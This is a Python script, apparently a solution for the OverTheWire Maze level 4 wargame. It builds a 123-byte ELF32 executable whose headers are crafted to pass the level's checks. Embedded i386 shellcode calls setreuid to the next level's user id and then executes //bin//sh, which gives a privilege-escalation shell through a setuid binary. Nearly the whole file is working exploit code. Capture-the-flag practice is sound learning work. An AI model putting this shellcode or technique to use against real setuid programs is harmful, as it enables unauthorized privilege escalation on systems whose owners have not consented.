#!/usr/bin/env python3
"""Build a <=123-byte ELF32 executable for OverTheWire Maze level 4 (authorized public wargame).

maze4 checks:
  - file bytes [7] * [8] == p_paddr of first program header (both 0 here)
  - st_size <= 123 (0x7b)
Then execv(argv[1], NULL) with euid maze5.
The tiny ELF maps itself with PT_LOAD (RWX) and its entry shellcode does
setreuid(15005, 15005) and execve("//bin//sh", ["//bin//sh", NULL], NULL).
"""
import struct
import sys

# i386 shellcode: setreuid(15005,15005); execve("//bin//sh", argv, NULL)
# 15005 = 0x3a9d
CODE = (
    b"\x68\x9d\x3a\x00\x00"   # push 0x3a9d
    b"\x5b"                   # pop ebx
    b"\x53"                   # push ebx
    b"\x59"                   # pop ecx
    b"\x6a\x46"               # push 0x46 (__NR_setreuid)
    b"\x58"                   # pop eax
    b"\xcd\x80"               # int 0x80
    b"\x31\xc0"               # xor eax,eax
    b"\x50"                   # push eax (NULL)
    b"\x68\x2f\x2f\x73\x68"   # push "//sh"
    b"\x68\x2f\x62\x69\x6e"   # push "/bin"
    b"\x89\xe3"               # mov ebx,esp
    b"\x50"                   # push eax (NULL argv[1])
    b"\x53"                   # push ebx (argv[0])
    b"\x89\xe1"               # mov ecx,esp
    b"\x31\xd2"               # xor edx,edx
    b"\xb0\x0b"               # mov al,0xb
    b"\xcd\x80"               # int 0x80
)

BASE = 0x08048000
EHDR_SIZE = 52
PHDR_SIZE = 32
code_off = EHDR_SIZE + PHDR_SIZE
filesz = code_off + len(CODE)
assert filesz <= 123, f"tiny ELF too large: {filesz} > 123"

e_ident = (
    b"\x7fELF"
    + bytes([1, 1, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0])  # class32, LSB, version, OSABI=0, ABIVERSION=0
)
ehdr = e_ident + struct.pack(
    "<HHIIIIIHHHHHH",
    2,              # ET_EXEC
    3,              # EM_386
    1,              # EV_CURRENT
    BASE + code_off,  # e_entry
    EHDR_SIZE,      # e_phoff
    0,              # e_shoff
    0,              # e_flags
    EHDR_SIZE,      # e_ehsize
    PHDR_SIZE,      # e_phentsize
    1,              # e_phnum
    0,              # e_shentsize
    0,              # e_shnum
    0,              # e_shstrndx
)
assert len(ehdr) == EHDR_SIZE
phdr = struct.pack(
    "<IIIIIIII",
    1,              # PT_LOAD
    0,              # p_offset
    BASE,           # p_vaddr
    0,              # p_paddr == bytes[7]*bytes[8] == 0
    filesz,         # p_filesz
    filesz,         # p_memsz
    7,              # p_flags RWX
    0x1000,         # p_align
)
assert len(phdr) == PHDR_SIZE
blob = ehdr + phdr + CODE
assert len(blob) == filesz <= 123
out = sys.argv[1] if len(sys.argv) > 1 else "tiny"
with open(out, "wb") as f:
    f.write(blob)
print(f"wrote {out}: {len(blob)} bytes, entry=0x{BASE + code_off:x}, code_len={len(CODE)}")
